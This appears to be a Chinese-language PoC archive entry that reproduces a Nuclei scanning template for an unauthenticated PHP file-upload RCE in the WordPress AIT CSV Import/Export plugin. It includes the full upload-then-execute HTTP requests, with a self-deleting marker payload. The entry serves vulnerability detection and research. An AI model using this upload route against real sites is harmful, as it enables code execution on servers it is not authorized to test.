---
title: 'ait-csv-import-export-rce: WordPress AIT CSV Import Export - Unauthenticated Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress AIT CSV Import Export
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/ait-csv-import-export-rce.yaml
biupoc_url: https://poc.biu.life/ti/3jI_mELXw0AQBYlZ-pwKgCOkPUR48qcMxtOejPL4KAGmIQJTSo0ufUFq8tdW-PpKj6F6JHJPNVuuY4Wg-6WZAI4mnDDK-Au4BUvrAgWWnuLZJxdCY_fhKT_MJhth6cuNvXfYpOwH1dWggXY
references:
- https://nvd.nist.gov/vuln/detail/CVE-2020-36849
- https://github.com/rapid7/metasploit-framework/blob/master/modules/exploits/multi/http/wp_ait_csv_rce.rb
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-ait-themes-csv-import-export-arbitrary-file-upload-3-0-3/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/ait-csv-import-export/ait-csv-importexport-303-arbitrary-file-upload
- https://github.com/advisories/GHSA-q6q7-289w-x495
- https://www.rapid7.com/db/modules/exploit/multi/http/wp_ait_csv_rce/
- https://wpscan.com/vulnerability/36e699a4-91f2-426d-ba14-26036fbfeaea/
- https://github.com/advisories/GHSA-p27j-qf57-7cm7
- https://packetstorm.news/files/id/160918
- https://vulncheck.com/advisories/wordpress-ait-csv-import-export-plugin-rce
---

# ait-csv-import-export-rce: WordPress AIT CSV Import Export - Unauthenticated Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3jI_mELXw0AQBYlZ-pwKgCOkPUR48qcMxtOejPL4KAGmIQJTSo0ufUFq8tdW-PpKj6F6JHJPNVuuY4Wg-6WZAI4mnDDK-Au4BUvrAgWWnuLZJxdCY_fhKT_MJhth6cuNvXfYpOwH1dWggXY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress AIT CSV Import Export
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The AIT CSV Import/Export plugin <= 3.0.3 allows unauthenticated remote attackers to upload and execute arbitrary PHP code. The upload-handler does not require authentication, nor validates the uploaded content.

## PoC

```yaml
id: ait-csv-import-export-rce

info:
  name: WordPress AIT CSV Import Export - Unauthenticated Remote Code Execution
  author: gy741
  severity: critical
  description: |
    The AIT CSV Import/Export plugin <= 3.0.3 allows unauthenticated remote attackers to upload and execute arbitrary PHP code. The upload-handler does not require authentication, nor validates the uploaded content.
  reference:
    - https://wpscan.com/vulnerability/10471
    - https://github.com/rapid7/metasploit-framework/blob/master//modules/exploits/multi/http/wp_ait_csv_rce.rb
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 9.8
    cwe-id: CWE-434
  metadata:
    max-request: 2
  tags: wp-plugin,rce,fileupload,unauth,wpscan,msf,wordpress,ait-csv,wp,intrusive,vuln

variables:
  string: "ait-csv-import-export-rce"

http:
  - raw:
      - |
        POST /wp-content/plugins/ait-csv-import-export/admin/upload-handler.php HTTP/1.1
        Host: {{Hostname}}
        Accept: */*
        Content-Type: multipart/form-data; boundary=------------------------ab360007dbae2de8

        --------------------------ab360007dbae2de8
        Content-Disposition: form-data; name="file"; filename="{{randstr}}.php"
        Content-Type: application/octet-stream

        sep=;<?php echo md5("{{string}}");unlink(__FILE__);?>

        --------------------------ab360007dbae2de8--
      - |
        GET /wp-content/uploads/{{randstr}}.php HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body_2
        words:
          - '{{md5(string)}}'
# digest: 4b0a004830460221009d491c6a5aee6cdc14c3068713d7d238c0ec1df4a7cc5e691a7624a1e09d65eb022100af80f6b46bd9fb9630b9af9de1399a3ca5dc7d666c55b859b422c77ff1018230:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ait-csv-import-export-rce-wordpress-ait-csv-import-export-unauthenticated-remote-code-exec.yaml`](../../pocs/2025/2025_ait-csv-import-export-rce-wordpress-ait-csv-import-export-unauthenticated-remote-code-exec.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/ait-csv-import-export-rce.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2020-36849
- https://github.com/rapid7/metasploit-framework/blob/master/modules/exploits/multi/http/wp_ait_csv_rce.rb
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-ait-themes-csv-import-export-arbitrary-file-upload-3-0-3/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/ait-csv-import-export/ait-csv-importexport-303-arbitrary-file-upload
- https://github.com/advisories/GHSA-q6q7-289w-x495
- https://www.rapid7.com/db/modules/exploit/multi/http/wp_ait_csv_rce/
- https://wpscan.com/vulnerability/36e699a4-91f2-426d-ba14-26036fbfeaea/
- https://github.com/advisories/GHSA-p27j-qf57-7cm7
- https://packetstorm.news/files/id/160918
- https://vulncheck.com/advisories/wordpress-ait-csv-import-export-plugin-rce
